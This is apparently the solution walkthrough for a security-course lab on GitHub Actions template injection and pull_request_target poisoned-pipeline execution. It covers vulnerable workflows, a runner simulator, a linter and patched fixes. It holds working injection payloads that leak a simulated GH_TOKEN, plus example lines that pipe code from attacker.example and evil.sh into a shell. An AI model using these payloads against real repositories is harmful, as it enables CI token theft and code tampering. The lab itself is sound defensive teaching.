# Solution — Lab 12.2 GitHub Actions injection linter

> **Spoiler warning.** This is the complete answer. Try the hints in [LAB.md](LAB.md) first; come back here when you are stuck or want to check your reasoning.
>
> **Time to follow along:** 45–60 minutes. **Where to run it:** any Linux or macOS shell with Python 3 and `bash`. Every command below runs from the lab directory:
> `cd modules/12-secure-sdlc-supply-chain/labs/actions-injection-lint`
> PyYAML is optional (the outputs below were captured with PyYAML 6.0.3 installed; the bundled `miniyaml` gives identical findings).

---

## 1. The bug in one paragraph

`vulnerable/workflows/triage.yml` pastes attacker-typed text straight into shell source code. Lines 23–24 contain `echo "New issue: ${{ github.event.issue.title }}"` and `if [[ "${{ github.event.issue.title }}" == *crash* ]]`, and line 29 contains `echo '${{ github.event.comment.body }}'`. The runner replaces every `${{ ... }}` with its value **before** bash sees the script, so the issue title becomes part of the program, not data handed to it. A title containing `$(...)` is command substitution, and a comment containing `'` closes the quote and starts a new command. Both run with `GH_TOKEN` in the environment and (because of line 10, `permissions: write-all`) a token that can push code. The second workflow, `pr-preview.yml`, has a worse design bug: `pull_request_target` (secrets + write token) checks out the fork's code at line 14 and runs `npm ci` / `npm run build` on it, on a persistent self-hosted runner, using actions pinned to mutable tags.

## 2. Background you need

- **How a `run:` step executes.** The runner (1) evaluates every `${{ expression }}` and splices the resulting string into the script text, (2) writes that text to a temp file, (3) runs `bash --noprofile --norc -eo pipefail <file>`. Step 1 is plain string templating with no escaping. This is template injection, the same class as SQL injection by string concatenation (Module 07).
- **Why `env:` is safe.** Values under `env:` are also expressions, but the result goes into the process *environment*. In the script you write `"$TITLE"`. Bash expands a variable once, as a word, and never re-parses `$( )`, `;` or quotes inside the value.
- **Who controls which field.** `github.repository` and `github.event.issue.number` are set by GitHub. `issue.title`, `issue.body`, `comment.body`, `pull_request.title`, `github.head_ref` (branch name) and commit messages are typed by whoever opened the issue or PR — anyone with a GitHub account.
- **`pull_request` vs `pull_request_target`.** `pull_request` from a fork runs with a read-only token and no secrets. `pull_request_target` runs the *base* repo's workflow *with* secrets; it is meant for labelling/commenting, never for running PR code.
- **Tags are mutable.** `uses: foo/bar@v4` resolves `v4` at run time. Whoever controls the repo can move the tag (tj-actions/changed-files, March 2025, CVE-2025-30066). A 40-hex commit SHA cannot be moved.

Module README: [§8.2 `pull_request_target`](../../README.md#82-pull_request_target), [§8.3 Expression injection](../../README.md#83-expression-injection), [§8.4 Least-privilege `GITHUB_TOKEN`](../../README.md#84-least-privilege-github_token), [§8.6 Pinning actions by SHA](../../README.md#86-pinning-actions-by-sha), [§8.7 Self-hosted runners](../../README.md#87-self-hosted-runners).

## 3. Step-by-step walkthrough

### Step 1 — Classify every `${{ }}` in `triage.yml`

```bash
cat -n vulnerable/workflows/triage.yml
```

```
    10	permissions: write-all            # BUG: every scope, for a job that only labels issues
    ...
    15	    env:
    16	      GH_TOKEN: ${{ secrets.GITHUB_TOKEN }}
    17	      GH_REPO: ${{ github.repository }}
    18	    steps:
    19	      - uses: actions/checkout@v4                 # BUG: mutable tag
    20	      - name: Label by title
    21	        # BUG: the title is pasted into the script text before bash ever runs
    22	        run: |
    23	          echo "New issue: ${{ github.event.issue.title }}"
    24	          if [[ "${{ github.event.issue.title }}" == *crash* ]]; then
    25	            gh issue edit "${{ github.event.issue.number }}" --add-label bug
    26	          fi
    27	      - name: Echo comment
    28	        if: github.event_name == 'issue_comment'
    29	        run: echo '${{ github.event.comment.body }}' >> triage.log   # BUG: same, single quotes don't help
```

| Expression | Where | Who controls it | Verdict |
|---|---|---|---|
| `secrets.GITHUB_TOKEN` | job `env:` | GitHub | safe (and it is the prize) |
| `github.repository` | job `env:` | GitHub | safe |
| `github.event.issue.title` | `run:` lines 23, 24 | issue author (anyone) | **injectable** |
| `github.event.issue.number` | `run:` line 25 | GitHub (an integer) | safe |
| `github.event.comment.body` | `run:` line 29 | commenter (anyone) | **injectable** |

### Step 2 — Fire the title payload at the vulnerable workflow

The malicious event is a normal `issues/opened` webhook whose title is:

```bash
cat exploit/events/issue-opened-malicious.json
```

```
    "title": "App crash$(echo \"PWNED token=$GH_TOKEN\" >&2) on login",
```

Run the simulator:

```bash
python3 exploit/simulate_runner.py vulnerable/workflows/triage.yml issues exploit/events/issue-opened-malicious.json
```

```
--- triage / Label by title (exit 0)
New issue: App crash on login
[sim] gh issue edit 7 --add-label bug
PWNED token=ghs_SIMULATEDtokenDoNotUse0000000000
PWNED token=ghs_SIMULATEDtokenDoNotUse0000000000
```

**What it means.** The token was printed — twice, because the title appears twice in the script (line 23 and line 24). Note that the issue still got labelled and the echoed title looks innocent (`App crash on login`): the payload wrote to stderr, so the substitution produced an empty string. In a real attack you would not notice anything in the logs except, maybe, an odd line.

**Under the hood.** You can see the exact script bash received by rendering the step yourself:

```bash
python3 - <<'EOF'
import sys, json; sys.path.insert(0,'exploit')
from simulate_runner import render
from lint_workflows import load_yaml
doc,_=load_yaml(open('vulnerable/workflows/triage.yml').read())
ev=json.load(open('exploit/events/issue-opened-malicious.json'))
print(render(doc['jobs']['triage']['steps'][1]['run'], {"github":{"event":ev}}))
EOF
```

```
echo "New issue: App crash$(echo "PWNED token=$GH_TOKEN" >&2) on login"
if [[ "App crash$(echo "PWNED token=$GH_TOKEN" >&2) on login" == *crash* ]]; then
  gh issue edit "7" --add-label bug
fi
```

```
  workflow YAML              runner (step 1: template)           bash (step 2: parse + run)
  ┌──────────────────┐       ┌─────────────────────────────┐     ┌──────────────────────────┐
  │echo "${{ title }}│ ───►  │echo "App crash$(echo PWNED  │ ──► │ $( ) is SYNTAX here:     │
  │"                 │ title │ token=$GH_TOKEN >&2) on ..."│     │ bash runs the inner echo │
  └──────────────────┘ spliced└─────────────────────────────┘     │ with GH_TOKEN in env     │
                       as TEXT                                    └──────────────────────────┘
```

Double quotes do not protect you: inside `"..."` bash still performs `$( )` command substitution. In a real repo the inner command would be `curl https://attacker.example/x | bash`, and with `permissions: write-all` the stolen token can push to `main`, create releases or edit workflows.

### Step 3 — Fire the comment payload (why single quotes don't help)

```bash
cat exploit/events/issue-comment-malicious.json
python3 exploit/simulate_runner.py vulnerable/workflows/triage.yml issue_comment exploit/events/issue-comment-malicious.json
```

```
  "comment": {"body": "thanks!'; echo \"PWNED token=$GH_TOKEN\"; echo '"}
...
--- triage / Label by title (exit 0)
New issue: App crash on login
[sim] gh issue edit 7 --add-label bug
--- triage / Echo comment (exit 0)
thanks!
PWNED token=ghs_SIMULATEDtokenDoNotUse0000000000
```

The rendered line (same `render` trick, step index 2) is:

```
echo 'thanks!'; echo "PWNED token=$GH_TOKEN"; echo '' >> triage.log
```

Single quotes stop bash from expanding `$` **inside** them, but the attacker simply types a `'` to end the quoted string. Any quoting you add in the template, the attacker can close, because they control raw characters of the source code. The only fix is to not put the value in the source at all.

### Step 4 — Run the same payloads against the patched workflow

```bash
python3 exploit/simulate_runner.py patched/workflows/triage.yml issues exploit/events/issue-opened-malicious.json
```

```
--- triage / Label by title (exit 0)
New issue: App crash$(echo "PWNED token=$GH_TOKEN" >&2) on login
[sim] gh issue edit 7 --add-label bug
```

The payload is printed **literally**: it is now the value of `$TITLE`, and bash does not re-parse values. The issue is still labelled because `*crash*` still matches.

```bash
python3 exploit/simulate_runner.py patched/workflows/triage.yml issue_comment exploit/events/issue-comment-malicious.json
```

```
--- triage / Label by title (exit 0)
New issue: App crash on login
[sim] gh issue edit 7 --add-label bug
--- triage / Echo comment (exit 0)

```

Nothing is printed for the comment step because the patched step writes `printf '%s\n' "$BODY" >> triage.log`: the raw comment went into the log file, and no token appeared.

### Step 5 — Understand `pr-preview.yml` (poisoned pipeline execution)

```bash
cat -n vulnerable/workflows/pr-preview.yml
```

```
     4	on:
     5	  pull_request_target:            # runs in the BASE repo's context: secrets + write token
     ...
    10	    runs-on: [self-hosted, linux]                 # BUG: persistent runner reachable from fork PRs
    11	    steps:
    12	      - uses: actions/checkout@v4
    13	        with:
    14	          ref: ${{ github.event.pull_request.head.sha }}    # BUG: checks out the attacker's code
    ...
    20	        uses: tj-actions/changed-files@v45        # BUG: tag; this exact tag was repointed in March 2025
    21	      - name: Build
    22	        run: |
    23	          npm ci                                  # runs the fork's install scripts...
    24	          npm run build                           # ...and the fork's package.json "build"
    25	        env:
    26	          DEPLOY_TOKEN: ${{ secrets.PREVIEW_DEPLOY_TOKEN }}
    27	      - name: Announce
    28	        run: echo "Preview for branch ${{ github.head_ref }} by ${{ github.event.pull_request.user.login }}"
```

A fork author controls every file in the checked-out tree. Three places their code runs, with `DEPLOY_TOKEN` and the base repo's token available:

1. **Install scripts** — `npm ci` runs `preinstall`/`postinstall` from the fork's `package.json` and from any dependency the fork adds.
2. **The build script** — `npm run build` runs whatever the fork's `package.json` says `build` is.
3. **Config and tool files** — `.npmrc`, `webpack.config.js`, a local action under `./.github/actions/`, even a modified `node_modules/.bin` shim.

Plus: line 28 is a GHA001 too (`github.head_ref` is a branch name the attacker picks; `a";curl${IFS}evil.sh|sh;#` is a valid ref). The self-hosted runner means the attacker can leave a backdoor that runs in *later* jobs. `user.login` is safe: logins are limited to `[A-Za-z0-9-]`.

```
  fork PR ──► pull_request_target (base workflow, SECRETS, write token)
                 │
                 ├─ checkout head.sha   ◄── attacker's files now on disk
                 ├─ npm ci              ◄── attacker's postinstall runs     ┐
                 ├─ npm run build       ◄── attacker's build script runs    ├─ with DEPLOY_TOKEN
                 └─ self-hosted runner  ◄── persists between jobs           ┘   and repo token
```

### Step 6 — Run the linter on both trees

```bash
python3 exploit/lint_workflows.py vulnerable/workflows; echo "rc=$?"
```

```
vulnerable/workflows/pr-preview.yml:9: GHA003 [medium] job `preview`: no `permissions:` block here or at top level, so the token gets the repository/org default, which is read-write on many older repos
vulnerable/workflows/pr-preview.yml:10: GHA005 [high] job `preview`: self-hosted runner on ['pull_request_target']; outside contributors' code or input reaches a persistent machine inside your network
vulnerable/workflows/pr-preview.yml:12: GHA004 [medium] `actions/checkout@v4` is pinned to a mutable ref `v4`; ...
vulnerable/workflows/pr-preview.yml:14: GHA002 [critical] job `preview`: ['pull_request_target'] checks out the PR head; any later build/test/install step runs attacker code with secrets and a write token (poisoned pipeline execution)
vulnerable/workflows/pr-preview.yml:15: GHA004 [medium] `actions/setup-node@v4` is pinned to a mutable ref `v4`; ...
vulnerable/workflows/pr-preview.yml:20: GHA004 [medium] `tj-actions/changed-files@v45` is pinned to a mutable ref `v45`; ...
vulnerable/workflows/pr-preview.yml:28: GHA001 [critical] job `preview`, step `Announce`: `${{ github.head_ref }}` is attacker-controlled and is expanded into the `run:` text before the shell parses it; pass it via `env:` and reference "$VAR" instead
vulnerable/workflows/triage.yml:10: GHA003 [high] top-level `permissions: write-all` grants every GITHUB_TOKEN scope to every job; declare the minimum per job
vulnerable/workflows/triage.yml:19: GHA004 [medium] `actions/checkout@v4` is pinned to a mutable ref `v4`; ...
vulnerable/workflows/triage.yml:23: GHA001 [critical] job `triage`, step `Label by title`: `${{ github.event.issue.title }}` is attacker-controlled ...
vulnerable/workflows/triage.yml:24: GHA001 [critical] job `triage`, step `Label by title`: `${{ github.event.issue.title }}` is attacker-controlled ...
vulnerable/workflows/triage.yml:29: GHA001 [critical] job `triage`, step `Echo comment`: `${{ github.event.comment.body }}` is attacker-controlled ...
12 finding(s) (parser: pyyaml)
rc=1
```

```bash
python3 exploit/lint_workflows.py patched/workflows; echo "rc=$?"
LINT_PARSER=mini python3 exploit/lint_workflows.py vulnerable/workflows | tail -1
```

```
0 finding(s) (parser: pyyaml)
rc=0
12 finding(s) (parser: miniyaml)
```

All five rules fire on the vulnerable tree, nothing fires on the patched tree, and both parsers agree. Exit code 1 means "findings", which is what lets you use the linter as a CI gate.

### Step 7 — The `on:` trap

```bash
python3 -c "import yaml;print(list(yaml.safe_load(open('vulnerable/workflows/triage.yml')).keys()))"
```

```
['name', True, 'permissions', 'jobs']
```

PyYAML implements YAML 1.1, where bare `on` means boolean `true`. A linter that does `doc.get("on")` would see no triggers and skip GHA002/GHA005 — a silent false negative. `load_yaml` renames the `True` key back to `"on"`.

## 4. The exploit, explained line by line

`exploit/simulate_runner.py` — the order of operations is the whole point:

```python
EXPR = re.compile(r"\$\{\{(.*?)\}\}", re.S)
def render(text, ctx):
    return EXPR.sub(lambda m: lookup(ctx, m.group(1)), str(text))
```
Plain regex substitution: the value is pasted in with no escaping, exactly like the real runner.

```python
env.update({k: render(v, ctx) for k, v in (step.get("env") or {}).items()})
script = 'gh() { echo "[sim] gh $*"; }\n' + render(step["run"], ctx)
```
`env:` values are rendered too, but they go into the `env` dict (process environment). `run:` is rendered into the **script text**. A stub `gh` function replaces the real CLI so nothing leaves the machine.

```python
p = subprocess.run(["bash", "--noprofile", "--norc", "-eo", "pipefail", path], ...)
```
The same bash invocation the runner uses for `shell: bash`.

`exploit/exploit.py` ties it together:

```python
findings, parsers = lint_paths([wf_dir])                       # part 1: static analysis
...
out = simulate(triage, ev_name, event(ev_file))                # part 2: dynamic proof
hit = f"PWNED token={FAKE_TOKEN}" in out
...
if impl == "vulnerable" and findings and not EXPECTED_RULES <= rules:
    print("EXPLOIT FAILED")                                    # linter must catch all 5 rules
...
if findings or any(injected):
    print("EXPLOIT SUCCEEDED: workflow is injectable / misconfigured")
```
Success means "there is attack surface": either the linter found something, or the fake token appeared in the output. Against `vulnerable/` it additionally requires that the linter reports all of GHA001–GHA005, so a weakened linter fails the lab. The `--legit` mode runs the benign event and checks that `gh issue edit 7 --add-label bug` still happens and that the title `"bad"` survives intact (your fix must not break the feature).

Key parts of `exploit/lint_workflows.py`:

- `UNTRUSTED` — a regex of attacker-settable fields (title/body, comment/review bodies, `head_ref`, commit messages and author names, `workflow_run.head_branch`, `toJSON(github.event)`).
- `check_script` — for every `${{ }}` inside a `run:` (or `actions/github-script` `script:`), if the inner expression matches `UNTRUSTED`, emit GHA001. It does not look at `env:` blocks, which is why the patched file is clean.
- `lint_job` → GHA002 when the trigger is in `{pull_request_target, workflow_run}` **and** an `actions/checkout` `ref:`/`repository:` mentions the PR head. GHA005 when `runs-on` contains `self-hosted` and the trigger is one outsiders can fire.
- `check_pin` → GHA004 unless the ref after `@` is 40 hex chars (`./local` actions are exempt; `docker://` needs `@sha256:`).
- `run` → GHA003 for `write-all` at top level or job level, or when neither level declares `permissions:`.

## 5. The fix, explained

### triage.yml

```diff
-permissions: write-all            # BUG: every scope, for a job that only labels issues
+permissions: {}                   # nothing by default; each job asks for what it needs
 jobs:
   triage:
+    permissions:
+      issues: write               # the only scope this job needs
 ...
-      - uses: actions/checkout@v4                 # BUG: mutable tag
+      - uses: actions/checkout@11bd71901bbe5b1630ceea73d27597364c9af683 # v4.2.2
+        with:
+          persist-credentials: false
       - name: Label by title
+        env:
+          TITLE: ${{ github.event.issue.title }}
+          NUMBER: ${{ github.event.issue.number }}
         run: |
-          echo "New issue: ${{ github.event.issue.title }}"
-          if [[ "${{ github.event.issue.title }}" == *crash* ]]; then
-            gh issue edit "${{ github.event.issue.number }}" --add-label bug
+          echo "New issue: $TITLE"
+          if [[ "$TITLE" == *crash* ]]; then
+            gh issue edit "$NUMBER" --add-label bug
           fi
       - name: Echo comment
         if: github.event_name == 'issue_comment'
-        run: echo '${{ github.event.comment.body }}' >> triage.log
+        env:
+          BODY: ${{ github.event.comment.body }}
+        run: printf '%s\n' "$BODY" >> triage.log
```

| Change | Why it closes the hole |
|---|---|
| Untrusted values moved to `env:`, referenced as `"$TITLE"` / `"$BODY"` | Code/data separation: the value never becomes script text, so `$( )`, `'` and `;` are just characters. |
| `printf '%s\n' "$BODY"` instead of `echo` | `echo` interprets options like `-e`/`-n` if the value starts with them; `printf '%s'` prints any string verbatim. |
| `permissions: {}` + job-level `issues: write` | Caps blast radius: even with a new injection bug, the token can only edit issues, not push code. |
| Checkout pinned to a SHA, `persist-credentials: false` | The action's code can't be swapped under you, and the token isn't left in `.git/config` for later steps. |

### pr-preview.yml

```diff
-  pull_request_target:
+  pull_request:
+permissions:
+  contents: read
-    runs-on: [self-hosted, linux]
+    runs-on: ubuntu-latest                        # GitHub-hosted: a fresh VM per job
-        with:
-          ref: ${{ github.event.pull_request.head.sha }}
+        with:
+          persist-credentials: false
-        uses: tj-actions/changed-files@v45
+        run: git diff --name-only "origin/${GITHUB_BASE_REF}...HEAD" || true
-          npm ci
+          npm ci --ignore-scripts
           npm run build
-        env:
-          DEPLOY_TOKEN: ${{ secrets.PREVIEW_DEPLOY_TOKEN }}
+      - uses: actions/upload-artifact@6f51ac03... # v4.5.0
-        run: echo "Preview for branch ${{ github.head_ref }} by ..."
+        env:
+          HEAD_REF: ${{ github.head_ref }}
+        run: echo "Preview for branch $HEAD_REF"
```

The fork's code still runs (`npm run build` is the point of a preview), but now it runs under `pull_request`: read-only token, no secrets, throwaway VM. The deploy that needs `PREVIEW_DEPLOY_TOKEN` moves to a separate `workflow_run` workflow that downloads the artifact and treats it as data. The third-party `changed-files` action is replaced by one `git diff` line: the safest dependency is the one you don't take.

### What the fix does NOT cover

- A SHA-pinned action can still be malicious or vulnerable, and a composite action you pin can itself `uses:` something unpinned.
- `env:` is not magic: if the script later does `eval "$TITLE"`, `bash -c "$TITLE"`, or passes it as an *option* (`git checkout "$BRANCH"` with branch `--upload-pack=...`), it is injectable again. Use `--` before untrusted positional arguments.
- `npm ci --ignore-scripts` doesn't stop a malicious *build* script from running; it only matters that it runs without secrets.
- The `workflow_run` deploy job is a new trust boundary: it must validate the artifact and never execute it or unzip it over the workspace.
- The linter is pattern-based. It doesn't follow taint through `steps.*.outputs` or `$GITHUB_ENV` (stretch goal 2).

## 6. Verify

```bash
bash test.sh; echo "rc=$?"
```

```
== parser self-test
ok   on as a key stays a string
ok   flow sequence
...
ok   miniyaml == PyYAML on vulnerable/workflows/triage.yml
parser self-test passed
== [mini] exploit vs vulnerable
vulnerable/workflows/pr-preview.yml:9: GHA003 [medium] job `preview`: no `permissions:` block ...
...
linter: 12 finding(s) (parser: miniyaml)
simulated runner, issues payload: token printed by injected command
simulated runner, issue_comment payload: token printed by injected command
EXPLOIT SUCCEEDED: workflow is injectable / misconfigured
ok
== [mini] exploit vs patched
linter: 0 finding(s) (parser: miniyaml)
simulated runner, issues payload: payload stayed data
simulated runner, issue_comment payload: payload stayed data
EXPLOIT FAILED: no findings, and the payloads stayed data
ok
== [mini] functional check vs patched
--- triage / Label by title (exit 0)
New issue: App crash on login (it's "bad")
[sim] gh issue edit 7 --add-label bug

functional check passed: benign crash issue labelled, title intact
== [pyyaml] exploit vs vulnerable
...
== [pyyaml] functional check vs patched
...
functional check passed: benign crash issue labelled, title intact
PASS: vulnerable workflows flagged and injectable; patched clean
rc=0
```

Without PyYAML you only see the `[mini]` blocks and the line `PyYAML not installed: skipping differential comparison`; that is still a pass.

## 7. If you're stuck / common mistakes

| Symptom | Cause | Fix |
|---|---|---|
| Your patched workflow still prints `PWNED` | One `${{ github.event.* }}` is still inside `run:` (often the `if [[ ... ]]` line) | Move **every** untrusted reference to `env:`; grep the file for `${{` inside `run:` |
| Functional check fails: no `gh issue edit` line | You quoted the pattern (`== "*crash*"`), which makes it a literal string match | Leave the right side of `==` unquoted inside `[[ ]]`: `[[ "$TITLE" == *crash* ]]` |
| Functional check fails: `"bad"` missing | You used `'$TITLE'` (single quotes) or stripped quotes from the value | Use `"$TITLE"` — double quotes, no re-parsing |
| Linter reports 0 triggers / misses GHA002 with PyYAML | YAML 1.1 parsed `on:` as `True` | Handle the `True` key like `load_yaml` does |
| `EXPLOIT FAILED` against `vulnerable/` with "linter missed rules" | Your linter edit dropped one of GHA001–GHA005 | Re-check each rule against the table in LAB.md |
| GHA003 still fires on your patched file | No `permissions:` at top level or job level | Add `permissions: {}` at top and the minimum per job |
| `ModuleNotFoundError: miniyaml` | Running the script from another directory with a copied file | Run from the lab dir; scripts add `exploit/` to `sys.path` themselves |

## 8. Check your understanding

<details><summary>1. Why does wrapping the expression in single quotes (<code>echo '${{ ... }}'</code>) not prevent injection?</summary>

The value is spliced into the source before bash parses it. The attacker controls raw characters, so they put a `'` in the comment to close the quote, then `; command;` and reopen with `'`. Any quoting done in the template can be closed by the attacker.
</details>

<details><summary>2. In the patched workflow the title still contains <code>$(echo ...)</code>. Why doesn't bash run it?</summary>

Bash performs parameter expansion on `"$TITLE"` once and uses the result as a word. It does not run command substitution, word splitting or quote removal on the *contents* of the expanded value. The `$( )` was never part of the script's syntax.
</details>

<details><summary>3. Is <code>${{ github.event.pull_request.user.login }}</code> in a <code>run:</code> an injection risk? What about <code>${{ github.head_ref }}</code>?</summary>

`user.login` is restricted by GitHub to letters, digits and hyphens, so it can't carry shell syntax. `head_ref` is a branch name chosen by the PR author, and git ref names can contain `"`, `;`, `$`, `{}` and `|` — it is injectable.
</details>

<details><summary>4. Why is switching <code>pr-preview.yml</code> to <code>pull_request</code> safe even though <code>npm run build</code> still runs the fork's code?</summary>

Under `pull_request` from a fork, the job gets a read-only token and no secrets, on a fresh GitHub-hosted VM. The code still runs, but there is nothing valuable to steal and nowhere persistent to hide. Running untrusted code is fine; running it next to secrets is the bug.
</details>

<details><summary>5. You pinned every action to a SHA. Name one supply-chain risk that remains.</summary>

Any of: the pinned commit itself is malicious or vulnerable; a composite action internally `uses:` an unpinned action; the SHA is a fork-network commit served under the parent repo's URL; `npm ci` still installs dependencies that may be malicious; Docker actions may pull a mutable base image at run time.
</details>
